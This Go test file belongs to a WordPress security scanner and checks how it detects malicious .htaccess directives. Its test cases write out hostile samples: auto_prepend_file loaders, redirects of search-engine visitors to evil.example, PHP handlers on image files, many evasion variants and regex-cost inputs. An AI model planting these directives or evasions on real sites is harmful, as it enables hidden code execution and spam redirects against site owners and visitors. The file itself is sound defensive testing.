package checks

import (
	"context"
	"fmt"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/encodia/wpatrol/internal/discovery"
	"github.com/encodia/wpatrol/internal/findings"
)

const googleRedirect = `RewriteEngine On
RewriteCond %{HTTP_REFERER} google [NC]
RewriteRule .* http://evil.example/ [R,L]
`

const wordpressHtaccess = `# BEGIN WordPress
<IfModule mod_rewrite.c>
RewriteEngine On
RewriteRule .* - [E=HTTP_AUTHORIZATION:%{HTTP:Authorization}]
RewriteBase /
RewriteRule ^index\.php$ - [L]
RewriteCond %{REQUEST_FILENAME} !-f
RewriteCond %{REQUEST_FILENAME} !-d
RewriteRule . /index.php [L]
</IfModule>
# END WordPress
`

// superCacheHtaccess has the structure of the rules of WP Super Cache.
const superCacheHtaccess = `# BEGIN WPSuperCache
<IfModule mod_rewrite.c>
RewriteEngine On
RewriteBase /
AddDefaultCharset UTF-8
RewriteCond %{REQUEST_URI} !^.*//.*$
RewriteCond %{REQUEST_METHOD} !POST
RewriteCond %{HTTP:Cookie} !^.*(comment_author_|wordpress_logged_in|wp-postpass_).*$
RewriteCond %{HTTP:X-Wap-Profile} !^[a-z0-9\"]+ [NC]
RewriteCond %{HTTP_USER_AGENT} !^.*(2.0\ MMP|240x320|Google\ Wireless\ Transcoder|webOS).* [NC]
RewriteCond %{DOCUMENT_ROOT}/wp-content/cache/supercache/%{SERVER_NAME}/$1/index.html -f
RewriteRule ^(.*) "/wp-content/cache/supercache/%{SERVER_NAME}/$1/index.html" [L]
</IfModule>
# END WPSuperCache
`

// rocketHtaccess has the structure of the rules of WP Rocket.
const rocketHtaccess = `# BEGIN WP Rocket
AddDefaultCharset UTF-8
<IfModule mod_mime.c>
AddType image/webp .webp
AddType text/html .html_gzip
AddEncoding gzip .html_gzip
</IfModule>
<FilesMatch "\.(css|js|html)$">
ForceType text/html
</FilesMatch>
<IfModule mod_rewrite.c>
RewriteEngine On
RewriteCond %{HTTP_USER_AGENT} !^(facebookexternalhit|WhatsApp).* [NC]
RewriteRule .* "/wp-content/cache/wp-rocket/%{HTTP_HOST}%{REQUEST_URI}/index.html" [L]
</IfModule>
# END WP Rocket
`

func TestHtaccessThreats(t *testing.T) {
	cases := []struct {
		name, content string
		// want is a piece of the message ("" = not reported).
		want string
	}{
		// Code run on every request.
		{"prepend", "php_value auto_prepend_file /tmp/x.php\n", "auto_prepend_file in .htaccess runs /tmp/x.php"},
		{"append", "php_value auto_append_file /tmp/x.php", "auto_append_file in .htaccess runs /tmp/x.php"},
		{"admin value", "php_admin_value auto_prepend_file /tmp/x.php", "/tmp/x.php"},
		{"case and quotes", "  PHP_Value\tAuto_Prepend_File  \"/tmp/a b.php\"", "/tmp/a b.php"},
		{"continued line", "php_value \\\n  auto_prepend_file \\\r\n '/tmp/x.php'\r\n", "/tmp/x.php"},
		{"inside IfModule", "<IfModule mod_php.c>\nphp_value auto_prepend_file /tmp/x.ico\n</IfModule>", "/tmp/x.ico"},
		{"fake Wordfence name", "php_value auto_prepend_file /tmp/wordfence-waf.php.ico", "wordfence-waf.php.ico"},
		{"control characters", "php_value auto_prepend_file /tmp/\x1b[2Jx.php", "runs /tmp/[2Jx.php"},

		{"prepend none", "php_value auto_prepend_file none\nphp_value auto_append_file \"None\"\nphp_value auto_append_file \"\"", ""},
		{"Wordfence loader", "<IfModule mod_php7.c>\nphp_value auto_prepend_file '/srv/site/wordfence-waf.php'\n</IfModule>", ""},
		{"comment", "# php_value auto_prepend_file /tmp/x.php", ""},
		{"continued comment", "# comment \\\nphp_value auto_prepend_file /tmp/x.php", ""},
		{"other PHP values", "php_value upload_max_filesize 64M\nphp_flag display_errors off", ""},

		// Redirects of the visitors of search engines.
		{"Google referrer", googleRedirect, "another site (evil.example)"},
		{"no R flag", "RewriteCond %{HTTP_REFERER} google\nRewriteRule .* https://evil.example/?k=$1", "evil.example"},
		{"list of engines", "RewriteCond %{HTTP_REFERER} .*(ask|bing|yahoo)\\. [NC,OR]\nRewriteCond %{HTTP_REFERER} .*aol.*\nRewriteRule ^(.*)$ http://evil.example/in.php [R=301,L]", "evil.example"},
		{"crawler", "RewriteCond %{HTTP_USER_AGENT} Googlebot\nRewriteRule .* http://evil.example/ [R=302]", "evil.example"},
		{"character classes", "RewriteCond %{HTTP_REFERER} ^https?://(www\\.)?[Gg][Oo]ogle\\.\nRewriteRule .* http://evil.example/", "evil.example"},
		{"header syntax", "RewriteCond %{HTTP:Referer} google\nRewriteRule .* http://evil.example/", "evil.example"},
		{"escaped address", "RewriteCond %{HTTP_REFERER} google\nRewriteRule .* http:\\/\\/evil.example\\/", "evil.example"},
		{"user in the address", "RewriteCond %{HTTP_REFERER} google\nRewriteRule .* http://example.com@evil.example/", "evil.example"},
		{"own host as a prefix", "RewriteCond %{HTTP_REFERER} google\nRewriteRule .* http://%{HTTP_HOST}.evil.example/", "evil.example"},
		{"own host as a suffix", "RewriteCond %{HTTP_REFERER} google\nRewriteRule .* http://evil-%{HTTP_HOST}/", "evil-"},
		{"look-alike domain", "RewriteCond %{HTTP_REFERER} google\nRewriteRule .* http://notexample.com/", "notexample.com"},
		{"with a negated condition", "RewriteCond %{HTTP_USER_AGENT} !bot\nRewriteCond %{HTTP_REFERER} google\nRewriteRule .* http://evil.example/", "evil.example"},
		{"expression condition", "RewriteCond expr \"%{HTTP_REFERER} =~ /google/\"\nRewriteRule .* http://evil.example/", "evil.example"},
		{"If section", "<If \"%{HTTP_HOST} != 'x' && %{HTTP_REFERER} =~ /google|bing/\">\nRedirect 302 / http://evil.example/\n</If>", "evil.example"},

		{"condition of an earlier rule", "RewriteCond %{HTTP_REFERER} google\nRewriteRule ^a$ /b [L]\nRewriteRule ^old$ https://other.example/ [R=301,L]", ""},
		{"redirect after the If section", "<If \"%{HTTP_REFERER} =~ /google/\">\nHeader set X-A b\n</If>\nRedirect /old https://other.example/", ""},
		{"negated If section", "<If \"!(%{HTTP_REFERER} =~ /google/)\">\nRedirect / https://other.example/\n</If>", ""},
		{"hotlink protection", "RewriteCond %{HTTP_REFERER} !^$\nRewriteCond %{HTTP_REFERER} !^https?://(www\\.)?example\\.com [NC]\nRewriteCond %{HTTP_REFERER} !google\\. [NC]\nRewriteRule \\.(jpe?g|png|gif)$ https://i.other.example/no.png [R,L]", ""},
		{"hotlink protection with a lookahead", "RewriteCond %{HTTP_REFERER} ^https?://(?!(www\\.)?(example|google)\\.)\nRewriteRule \\.jpg$ https://i.other.example/no.png [R]", ""},
		{"bot blocking", "RewriteCond %{HTTP_USER_AGENT} (baiduspider|yandexbot) [NC]\nRewriteRule .* - [F,L]", ""},
		{"bot blocking with a status", "RewriteCond %{HTTP_USER_AGENT} yandex [NC]\nRewriteRule .* http://other.example/ [R=403,L]", ""},
		{"prerender", "RewriteCond %{HTTP_USER_AGENT} googlebot|bingbot|yandex [NC,OR]\nRewriteCond %{QUERY_STRING} _escaped_fragment_\nRewriteRule ^(.*)$ https://service.prerender.example/https://example.com/$1 [P,L]", ""},
		{"same domain", "RewriteCond %{HTTP_USER_AGENT} googlebot\nRewriteRule ^old$ https://example.com/new [R=301,L]", ""},
		{"www", "RewriteCond %{HTTP_REFERER} google\nRewriteRule (.*) https://www.Example.com:443/$1 [R=301,L]", ""},
		{"mobile subdomain", "RewriteCond %{HTTP_USER_AGENT} iphone|googlebot-mobile [NC]\nRewriteRule (.*) https://m.example.com/$1 [R,L]", ""},
		{"HTTPS", "RewriteCond %{HTTP_USER_AGENT} googlebot\nRewriteRule (.*) https://%{HTTP_HOST}%{REQUEST_URI} [R=301,L]", ""},
		{"host from a condition", "RewriteCond %{HTTP_USER_AGENT} googlebot\nRewriteCond %{HTTP_HOST} ^www\\.(.+)$\nRewriteRule (.*) https://%1/$1 [R=301,L]", ""},
		{"path", "RewriteCond %{HTTP_USER_AGENT} googlebot\nRewriteRule ^a$ /b?u=http://other.example/ [L]", ""},
		{"redirect of everybody", "RewriteRule ^shop$ https://other.example/ [R=301,L]\nRedirect 301 /a https://other.example/", ""},
		{"word in another word", "RewriteCond %{HTTP_REFERER} climbing\nRewriteRule .* https://other.example/", ""},

		// PHP in files that are not PHP.
		{"image extension", "AddHandler application/x-httpd-php .jpg", "extension .jpg"},
		{"mixed extensions", "AddType application/x-httpd-php .php ico TXT", "extension .ico, .TXT"},
		{"handler of a panel", "AddHandler application/x-httpd-ea-php81 .php .png", "extension .png"},
		{"FilesMatch on an icon", "<FilesMatch \"\\.ico$\">\nSetHandler application/x-httpd-php\n</FilesMatch>", "files that are not PHP"},
		{"FilesMatch on PHP and images", "<FilesMatch \"\\.(php|jpe?g)$\">\nSetHandler application/x-httpd-php\n</FilesMatch>", "files that are not PHP"},
		{"FilesMatch on a name", "<FilesMatch ^logo$>\nSetHandler php-script\n</FilesMatch>", "files that are not PHP"},
		{"Files", "<Files *.txt>\nForceType application/x-httpd-php\n</Files>", "files that are not PHP"},
		{"every file", "SetHandler application/x-httpd-php", "files that are not PHP"},
		{"after a PHP section", "<Files *.php>\nSetHandler php-script\n</Files>\nSetHandler php-script", "files that are not PHP"},

		{"extensions of a panel", "AddHandler application/x-httpd-ea-php81 .php .php8 .phtml", ""},
		{"extensions with versions", "AddHandler application/x-httpd-alt-php74___lsphp .php .php74 .phtml", ""},
		{"FilesMatch on PHP", "<FilesMatch \"\\.(php4|php5|php3|php2|php|phtml)$\">\nSetHandler application/x-httpd-alt-php56\n</FilesMatch>", ""},
		{"FilesMatch of Debian", "<FilesMatch \".+\\.ph(ar|p|tml)$\">\nSetHandler application/x-httpd-php\n</FilesMatch>", ""},
		{"PHP-FPM", "<FilesMatch \\.php$>\n<If \"-f %{REQUEST_FILENAME}\">\nSetHandler \"proxy:unix:/run/php/php8.3-fpm.sock|fcgi://localhost\"\n</If>\n</FilesMatch>", ""},
		{"Files on PHP", "<Files ~ \"\\.php$\">\nSetHandler php-script\n</Files>\n<Files \"index.php\">\nSetHandler php-script\n</Files>", ""},
		{"source and labels", "AddType application/x-httpd-php-source .txt\nAddType text/x-php .txt", ""},
		{"Wordfence in uploads", wordfenceHtaccess, ""},

		{"WordPress", wordpressHtaccess, ""},
		{"WP Super Cache", superCacheHtaccess, ""},
		{"WP Rocket", rocketHtaccess, ""},
		{"empty", "", ""},
	}
	r := reviewerFor("www.example.com", "shop.example.net", "other-site.example")
	for _, c := range cases {
		got, _, sev, _ := r.threats([]byte(c.content))
		if got != "" && sev != findings.High {
			t.Errorf("%s: severity %s, want high", c.name, sev)
		}
		if (got == "") != (c.want == "") || !strings.Contains(got, c.want) {
			t.Errorf("%s: got %q, want %q", c.name, got, c.want)
		}
		if got != "" && !strings.Contains(got, "nginx ignores") {
			t.Errorf("%s: the message does not mention nginx: %q", c.name, got)
		}
	}

	// Without the address of the site the condition decides, and the finding
	// says so.
	unknown := reviewerFor()
	got, _, sev, _ := unknown.threats([]byte("RewriteCond %{HTTP_REFERER} google\nRewriteRule .* https://example.com/"))
	if sev != findings.Medium || !strings.Contains(got, "could not be read") {
		t.Errorf("unknown address: %s %q", sev, got)
	}
	if got, _, sev, _ := unknown.threats([]byte("RewriteCond %{HTTP_REFERER} google\nRewriteRule .* https://example.com/\nphp_value auto_prepend_file /x.php")); sev != findings.High {
		t.Errorf("unknown address and another directive: %s %q", sev, got)
	}
	if got, _, _, _ := unknown.threats([]byte("RewriteCond %{HTTP_REFERER} facebook\nRewriteRule .* https://example.com/")); got != "" {
		t.Errorf("unknown address, no search engine: %q", got)
	}
}

func reviewerFor(hosts ...string) *htaccessReviewer {
	return &htaccessReviewer{ctx: context.Background(), ownHosts: func() ([]string, bool) { return hosts, len(hosts) > 0 }, seen: map[fileKey]htaccessVerdict{}}
}

// Ways around the checks that work in Apache.
func TestHtaccessEvasions(t *testing.T) {
	const (
		cond = "RewriteCond %{HTTP_REFERER} google [NC]\n"
		rule = "RewriteRule .* http://evil.example/ [R,L]\n"
	)
	php := func(section, arg string) string {
		return "<" + section + " \"" + arg + "\">\nSetHandler application/x-httpd-php\n</" + section + ">\n"
	}
	r := reviewerFor("example.com")
	for _, content := range []string{
		// Other spaces.
		"php_value\fauto_prepend_file\f/tmp/x.php", "php_value\vauto_prepend_file /tmp/x.php",
		"AddHandler\fphp-script .jpg", "SetHandler\fapplication/x-httpd-php",
		"RewriteCond\f%{HTTP_REFERER} google\n" + rule,
		// Loaders of firewalls out of place.
		"php_value auto_prepend_file /tmp/wordfence-waf.php", "php_value auto_prepend_file /srv/../tmp/aios-bootstrap.php",
		"php_value auto_prepend_file /srv/wp-content/uploads/wordfence-waf.php", "php_value auto_prepend_file /srv/ninjafirewall.php",
		// Files that are not PHP.
		php("FilesMatch", `^photo\.dat$`), php("FilesMatch", "^photo$"), php("FilesMatch", `\.(php|dat)$`),
		php("FilesMatch", `\.(php|ttf)$`), php("FilesMatch", `\.(php|phtml|mp4)$`), php("FilesMatch", `^(logo\.ico|index\.php)$`),
		php("FilesMatch", `^(?!.*\.php$).*`), php("FilesMatch", `(?<!\.php)$`), php("FilesMatch", `\.php$|\.ico$`),
		php("FilesMatch", `\.php(\.ico)*$`), php("FilesMatch", `\.ph\w$`), php("FilesMatch", `\.\p{L}hp$`), php("FilesMatch", `(php`),
		php("Files", "photo*"), php("If", "%{REQUEST_URI} =~ /photo/"), php("If", "-e %{REQUEST_FILENAME} || 'ph' == 'x'"),
		php("If", `%{REQUEST_URI} =~ /\.php$/`), php("If", `!(%{REQUEST_FILENAME} =~ /\.php$/)`),
		// Names of search engines.
		"RewriteCond %{HTTP_REFERER} go+gle\\. [NC]\n" + rule, "RewriteCond %{HTTP_REFERER} g(oo)gle\n" + rule,
		"RewriteCond %{HTTP_REFERER} goo(g)?le\n" + rule, "RewriteCond %{HTTP_REFERER} go{2}gle\n" + rule,
		"RewriteCond %{HTTP_REFERER} g..gle\n" + rule, "RewriteCond %{HTTP_REFERER} [fg]oogle\n" + rule,
		"RewriteCond %{HTTP_REFERER} \\x67oogle\n" + rule, "RewriteCond %{HTTP_REFERER} (go+gle|neutral|é)\n" + rule,
		"RewriteCond %{HTTP_REFERER} (?>x)?+go+gle\n" + rule, "RewriteCond %{HTTP_USER_AGENT} b[i]ngb[o]t\n" + rule,
		"RewriteCond %{HTTP_REFERER} ba+idu\n" + rule, "RewriteCond %{HTTP_REFERER} (d)uck(d)uckgo\n" + rule,
		"RewriteCond %{HTTP_REFERER} ask.com\n" + rule, "RewriteCond %{HTTP_REFERER} ecosia|qwant\n" + rule,
		"RewriteCond %{LA-U:HTTP_REFERER} google\n" + rule,
		strings.Repeat("RewriteCond %{HTTP_REFERER} x\nRewriteRule .* https://a.example/\n", 300) + "RewriteCond %{HTTP_REFERER} go+gle\n" + rule,
		// Flags.
		cond + "RewriteRule .* http://evil.example/ [R,L] ,F", cond + "RewriteRule .* http://evil.example/ [R,L] # ,F,",
		// Destinations.
		cond + "RewriteRule .* %{REQUEST_SCHEME}://evil.example/ [R]", cond + "RewriteRule .* http%{ENV:S}://evil.example/ [R]",
		cond + "RewriteRule .* http:///evil.example/ [R]", cond + "RewriteRule .* http://%{ENV:T}/ [R]",
		cond + "RewriteRule .* %{ENV:T} [R]", cond + "RewriteRule .* http://%{HTTP_HOST}%{ENV:T}/ [R]",
		cond + "RewriteCond evil.example ^(.*)$\nRewriteRule .* http://%1/ [R]",
		cond + "RewriteCond %{HTTP_HOST}evil.example (evil.*)$\nRewriteRule .* http://%1/ [R]",
		// Expressions.
		"<If \"req('Referer') =~ /google/\">\nRedirect / http://evil.example/\n</If>",
		"<If \"http('Referer') =~ m#go+gle#i\">\nRedirect / http://evil.example/\n</If>",
		"<If \"%{REQ:Referer} =~ /google/\">\nRedirectMatch .* http://evil.example/\n</If>",
		"<If \"%{REQ_NOVARY:User-Agent} =~ /google/\">\nRedirectTemp / http://evil.example/\n</If>",
		"<If \"tolower(%{HTTP_REFERER}) =~ /google/\">\nRedirectPermanent / http://evil.example/\n</If>",
		"<If \"%{HTTP_REFERER} in { 'https://www.google.com/' }\">\nRedirect / http://evil.example/\n</If>",
		"<If \"%{HTTP_REFERER} -strcmatch '*google*'\">\nRedirect / http://evil.example/\n</If>",
		"<If \"!(%{HTTP_REFERER} !~ /google/)\">\nRedirect / http://evil.example/\n</If>",
		"<If \"%{HTTP_REFERER} !~ /google/\">\n</If>\n<Else>\nRedirect / http://evil.example/\n</Else>",
		"<If \"%{HTTP_REFERER} =~ /google/\">\n<IfModule x>\n" + rule + "</IfModule>\n</If>",
		"ForceType application/x-lsphp", "AddType application/x-lsphp .jpg",

		// Names in quotes, also of sections, and what Apache ignores.
		"\"php_value\" auto_prepend_file /tmp/x.php", "'AddHandler' php-script .jpg",
		"\"RewriteCond\" %{HTTP_REFERER} google\n\"RewriteRule\" .* http://evil.example/",
		"<FilesMatch \"\\.php$\">\n\"</FilesMatch>\"\nSetHandler php-script",
		"<If \"%{HTTP_REFERER} !~ /google/\">\n\"</If>\"\n<Else>\nRedirect / http://evil.example/\n</Else>",
		"<Files *.jpg>.php\nSetHandler php-script\n</Files>",
		cond + "RewriteRule .* http://evil.example/ [R,L]\x00,F]", cond + "RewriteRule ^|\\\\ - http://evil.example/ [R,L]",
		cond + "RewriteRule .* http://evil.example/ [R=0302,L]",
		// Rules that may not count do not cancel the conditions.
		cond + "<IfModule none.c>\nRewriteRule ^ -\n</IfModule>\n" + rule, cond + "<Files nothing>\nRewriteRule ^ -\n</Files>\n" + rule,
		"<IfModule mod_rewrite.c>\n" + cond + "</IfModule>\n" + rule, cond + "<IfModule mod_rewrite.c>\n" + rule + "</IfModule>",
		"<Files *.php>\n<FilesMatch x>\n</FilesMatch>\n</Files>\nSetHandler php-script",
		// PHP set by a rule or as a type.
		"RewriteRule \\.jpg$ - [H=application/x-httpd-php]", "RewriteRule \\.jpg$ - [L,T=application/x-httpd-php]",
		"RewriteRule !\\.php$ - [handler=php-script]", "AddType php-script .jpg", "ForceType php-script",
		php("FilesMatch", "[(?!]|\\.jpg$|[)]x]\\.php$"),
		// Streams with the name of a firewall.
		"php_value auto_prepend_file \"phar:///tmp/a.phar.jpg/wordfence-waf.php\"",
		"php_value auto_prepend_file \"php://filter/read=convert.base64-decode/resource=/srv/wordfence-waf.php\"",
		// Lookaheads, codes.
		"RewriteCond %{HTTP_REFERER} ^(?=.*google)\n" + rule, "RewriteCond %{HTTP_REFERER} !^(?!.*google)\n" + rule,
		"RewriteCond %{HTTP_REFERER} g[[:alpha:]]+gle\\.de\n" + rule, "RewriteCond %{HTTP_REFERER} go+gle\\.(de|fr)\n" + rule, "RewriteCond %{HTTP_REFERER} \\x67o\\157gle\\.de\n" + rule,
		"RewriteCond %{HTTP_USER_AGENT} Android.*Go+glebot\n" + rule, "RewriteCond %{HTTP_REFERER} (go+gle|3982d8c)\n" + rule,
		// Addresses.
		cond + "RewriteCond http://evil.example/ (.*)\nRewriteRule .* %1 [R,L]", cond + "RewriteRule .* h%{ENV:NO}ttp://evil.example/ [R,L]",
		cond + "RewriteRule (zz)?.* $1http://evil.example/ [R,L]", cond + "RewriteCond %{HTTP_HOST} ([a-z]+)$\nRewriteRule .* http://evil.%1/ [R,L]",
		cond + "RewriteCond %{HTTP_HOST} ([a-z]+)$\nRewriteRule .* http://%1/ [R,L]",
		cond + "RewriteCond evil.example (.*) [OR]\nRewriteCond %{HTTP_HOST} (.*)\nRewriteRule .* http://%1/ [R,L]",
		cond + "RewriteCond evil.example (.*)\nRewriteCond %{HTTP_HOST} >0\nRewriteRule .* http://%1/ [R,L]",
		cond + "RewriteRule .* http:%{ENV:S}evil.example/ [R,L]",
		// Other expressions.
		"<If \"'%{HTTP_REFERER}x' =~ /google/\">\nRedirect / http://evil.example/\n</If>",
		"<If \"%{tolower:%{HTTP_REFERER}} =~ /google/\">\nRedirect / http://evil.example/\n</If>",
		"<If \"'https://www.google.de/' == %{HTTP_REFERER}\">\nRedirect / http://evil.example/\n</If>",
	} {
		if got, _, sev, _ := r.threats([]byte(content)); got == "" || sev != findings.High {
			t.Errorf("not reported (%s): %.300q", sev, content)
		}
	}
}

// Legitimate files seen in the wild, or close to them.
func TestHtaccessLegitimate(t *testing.T) {
	php := func(pattern string) string {
		return "<FilesMatch \"" + pattern + "\">\nSetHandler application/x-httpd-php81\n</FilesMatch>\n"
	}
	r := reviewerFor("shop.example.com", "network-site.example")
	for _, content := range []string{
		"php_value auto_prepend_file \"/home/u/public_html/wp-content/nfwlog/ninjafirewall.php\"",
		"php_value auto_prepend_file '/home/u/public_html/aios-bootstrap.php'",
		"RewriteCond %{HTTP_USER_AGENT} (Baiduspider|YandexBot|MJ12bot) [NC]\nRewriteRule ^.*$ http://127.0.0.1/ [R=301,L]",
		"RewriteCond %{HTTP_USER_AGENT} ^Baiduspider\nRewriteRule .* http://localhost/ [R,L]",
		"RewriteCond %{HTTP_USER_AGENT} ^Baiduspider\nRewriteRule .* http://%{REMOTE_ADDR}/ [R,L]",
		"RewriteCond %{HTTP_USER_AGENT} ^Baiduspider\nRewriteRule .* http://a.example/ [F,L]",
		"RewriteCond %{HTTP_USER_AGENT} ^Baiduspider\nRewriteRule .* http://a.example/ [G]",
		"RewriteCond %{HTTP_USER_AGENT} googlebot\nRewriteRule ^(.*)$ https://prerender.example/https://%{HTTP_HOST}/$1 [proxy,L]",
		"RewriteCond %{HTTP_USER_AGENT} googlebot\nRewriteRule (.*) https://m.example.com/$1 [R]",
		"RewriteCond %{HTTP_USER_AGENT} googlebot\nRewriteRule (.*) https://example.com/$1 [R]",
		"RewriteCond %{HTTP_USER_AGENT} googlebot\nRewriteRule (.*) https://www.network-site.example/$1 [R]",
		"RewriteCond %{HTTP_USER_AGENT} googlebot\nRewriteRule ^ http%{ENV:S}://%{HTTP_HOST}%{REQUEST_URI} [R]",
		"RewriteCond %{HTTP_USER_AGENT} googlebot\nRewriteCond %{HTTP_HOST} ^www\\.(.+)$\nRewriteCond %{HTTPS} !on\nRewriteRule ^ https://%1%{REQUEST_URI} [R=301,L]",
		"RewriteCond %{HTTP_USER_AGENT} android|iphone|mobile [NC]\nRewriteRule (.*) https://app.example/$1 [R]",
		"RewriteCond %{HTTP_USER_AGENT} (bot|crawl|spider) [NC]\nRewriteRule (.*) https://a.example/$1 [R]",
		"RewriteCond %{HTTP_REFERER} ^https?://(www\\.)?[a-z]+\\.com\nRewriteRule (.*) https://a.example/$1 [R]",
		"<If \"%{HTTP_REFERER} -strmatch '*://partner.example/*'\">\nRedirect / https://a.example/\n</If>",
		"<If \"%{HTTP_REFERER} =~ /google/\">\n</If>\n<Else>\nRedirect /a https://a.example/\n</Else>",
		php(`\.p(hp[3457]?|html)$`), php(`\.(?i:php|phtml)$`), php(`\.php\d{0,1}$`), php(`\.php\d*$`), php(".php$"), php(`\.php`),
		php(`^(index|wp-login)\.php$`), php(`\.[pP][hH][pP]$`), php(`^(?!config).*\.php$`), php(`[^/]+\.ph(p|tml|ar)$`),
		"<If \"%{REQUEST_FILENAME} =~ /\\.php$/\">\nSetHandler php-script\n</If>",
		php(`^[a-z0-9_-]{1,64}\.php$`), php(`^\w{1,10}\.php$`), php(`\.(ph(p|ar|tml)[0-9]{0,2})$`),
		"<FilesMatch \\.php$>\n<IfModule x>\n</IfModule>\nSetHandler php-script\n</FilesMatch>",
		"<Files *.php>\n<FilesMatch ^a>\nSetHandler php-script\n</FilesMatch>\n</Files>",
		"RewriteRule \\.php$ - [H=proxy:unix:/run/php/php-fpm.sock|fcgi://localhost]",
		"RewriteRule ^(.+\\.php)s$ $1 [T=application/x-httpd-php-source]",
		"RewriteCond %{HTTP_USER_AGENT} ^(curl|wget|python|java|go|perl)\nRewriteRule (.*) https://a.example/$1 [R]",
		"RewriteCond %{HTTP_REFERER} e\\.com\nRewriteRule (.*) https://a.example/$1 [R]",
		"RewriteCond %{HTTP_REFERER} (кнопка|semalt)\\.com\nRewriteRule (.*) https://a.example/$1 [R]",
		"RewriteCond %{HTTP_USER_AGENT} ^(?>iPhone|Android)\nRewriteRule (.*) https://a.example/$1 [R]",
		"RewriteCond %{HTTP_REFERER} www\\..*\\.(goggles|legal)\\.com\nRewriteRule (.*) https://a.example/$1 [R]",
		strings.Repeat("RewriteCond %{HTTP_REFERER} spam-site\\.com [NC,OR]\n", 300) + "RewriteCond %{HTTP_REFERER} semalt\nRewriteRule .* https://a.example/ [R]",
		"RewriteCond %{HTTP_USER_AGENT} googlebot\nRewriteCond %{HTTP_HOST} ^(www\\.)?(.+)$\nRewriteRule ^ https://www.%2%{REQUEST_URI} [R=301]",
		"RewriteCond %{HTTP_USER_AGENT} googlebot\nRewriteCond %{REQUEST_URI} (.+)/$\nRewriteRule ^ %1 [R=301,L]",
		"<If \"%{HTTP_USER_AGENT} !~ /googlebot/ && %{ENV:C} == 'DE'\">\n</If>\n<Else>\nRedirect /a https://a.example/\n</Else>",
		// LiteSpeed Cache and W3 Total Cache.
		"RewriteCond %{HTTP_USER_AGENT} Mobile|Android|Silk/|Kindle|Opera\\ Mini [NC]\nRewriteRule .* - [E=Cache-Control:vary=%{ENV:LSCACHE_VARY_VALUE}+ismobile]",
		"RewriteCond %{HTTP_REFERER} (google\\.com|yahoo\\.com|bing\\.com) [NC]\nRewriteRule .* - [E=W3TC_REF:_search_engines]\nRewriteRule ^old$ https://x.example/ [R]",
	} {
		if got, _, _, _ := r.threats([]byte(content)); got != "" {
			t.Errorf("reported %q: %q", got, content)
		}
	}
}

// A condition that cannot be understood is not said to be about search
// engines.
func TestHtaccessUnclear(t *testing.T) {
	r := reviewerFor("example.com")
	for _, c := range []string{`%{HTTP_REFERER} (?(?=x)y|z)`, `%{HTTP_REFERER} \p{L}oo`, `%{HTTP_REFERER} (x)\1`, `%{HTTP_REFERER} >https://www.goo`,
		`%{HTTP_USER_AGENT} "(?x) g o o"`, `expr "%{HTTP_REFERER} =~ /zz&&|google/"`} {
		got, _, sev, _ := r.threats([]byte("RewriteCond " + c + "\nRewriteRule .* http://evil.example/"))
		if sev != findings.Medium || !strings.Contains(got, "could not be understood") || strings.Contains(got, "search engines") {
			t.Errorf("%s: %s %q", c, sev, got)
		}
	}
}

// What an attacker puts in the file must not fill a notification, nor hide
// its own text.
func TestHtaccessMessageLimits(t *testing.T) {
	r := reviewerFor("example.com")
	ext := strings.Repeat("x", 199)
	got, _, _, _ := r.threats([]byte("AddHandler php-script" + strings.Repeat(" ."+ext, 10) +
		"\nphp_value auto_prepend_file /" + ext + "\nphp_value auto_append_file /" + ext +
		strings.Repeat("\nAddHandler php-script .jpg\nSetHandler php-"+ext, 5)))
	if n := len([]rune(got)); n == 0 || n > maxHtaccessMessage+120 {
		t.Errorf("message of %d characters", n)
	}
	got, _, _, _ = r.threats([]byte("php_value auto_prepend_file /a\u202eb\u2028c\u200bd.php"))
	if !strings.Contains(got, "/abcd.php") {
		t.Errorf("characters to drop: %q", got)
	}
}

// Files written to be expensive.
func TestHtaccessCost(t *testing.T) {
	r := reviewerFor("example.com")
	rule := "\nRewriteRule .* http://a.example/\n"
	for name, line := range map[string]string{ // # is replaced with a number
		"unicode classes": "<FilesMatch ph|a|#|[" + strings.Repeat(`\pL\pN\pS\pM`, 300) + "]>\n</FilesMatch>\n",
		"folded ranges":   "<FilesMatch (?i)[b-\\x{10fffe}]php#>\n</FilesMatch>\n",
		"ASCII classes":   "<FilesMatch (?i)([^a]|#){5}ph[p-z]>\n</FilesMatch>\n",
		"repetitions":     "<FilesMatch ((\\w{9}){9}){9}\\.php#>\n</FilesMatch>\n",
		"alternatives":    "<FilesMatch " + strings.Repeat("(p|h|t)", 40) + "#>\n</FilesMatch>\n",
		"nested stars":    "<FilesMatch " + strings.Repeat("(", 60) + "a" + strings.Repeat("*b?)", 60) + "#>\n</FilesMatch>\n",
		"optional":        "RewriteCond %{HTTP_REFERER} (((" + strings.Repeat(".?", 2000) + "){9}){9}){9}z#" + rule,
		"short":           "RewriteCond %{HTTP_REFERER} (((.?.?){9}){9}){9}z#" + rule,
		"expression":      "RewriteCond expr \"%{HTTP_REFERER} google#" + strings.Repeat("&&", 2000) + "\"" + rule,
		"brackets":        "RewriteCond %{HTTP_REFERER} #" + strings.Repeat("[a", 2000) + rule,
		"one long line":   "RewriteCond %{HTTP_REFERER} #" + strings.Repeat("[a(?!", 200000) + rule,
		"open variables":  "RewriteCond \"#" + strings.Repeat("%{%1", 50000) + "\" x" + rule,
		"open scheme":     "RewriteCond %{HTTP_REFERER} google\nRewriteRule .* #" + strings.Repeat("%{%1", 50000) + "://a.example/\n",
		"sections":        "<IfModule #>\nRewriteCond %{HTTP_REFERER} x\n",
	} {
		var b strings.Builder
		for i := 0; b.Len() == 0 || b.Len() < maxHtaccess/4; i++ {
			b.WriteString(strings.ReplaceAll(line, "#", strconv.Itoa(i)))
		}
		start := time.Now()
		r.threats([]byte(b.String()))
		d := time.Since(start)
		t.Logf("%s: %v", name, d)
		if d > 10*time.Second { // far above what it takes, for the race detector
			t.Errorf("%s: %v for one file", name, d)
		}
	}
}

// The allow-list malware is in every directory: one finding, and the one in
// the web root on its own. Every other file has its own, so that ignoring
// one does not hide the others.
func TestHtaccessGroups(t *testing.T) {
	const prepend = "\nphp_value auto_prepend_file /tmp/x.php\n"
	root := t.TempDir()
	site := classicSite(root)
	dirs := []string{"themes/a", "themes/b", "uploads/a", "uploads/b"}
	write(t, filepath.Join(root, ".htaccess"), lockHtaccess+prepend)
	for _, d := range dirs {
		write(t, filepath.Join(site.ContentDir, filepath.FromSlash(d), ".htaccess"), lockHtaccess+prepend)
	}
	check := func(c Check, want ...string) {
		t.Helper()
		fs, err := c.Run(context.Background(), site)
		identified(t, fs)
		if err != nil || len(fs) != len(want) {
			t.Fatalf("%s: %v\n%s", c.ID(), err, messages(fs))
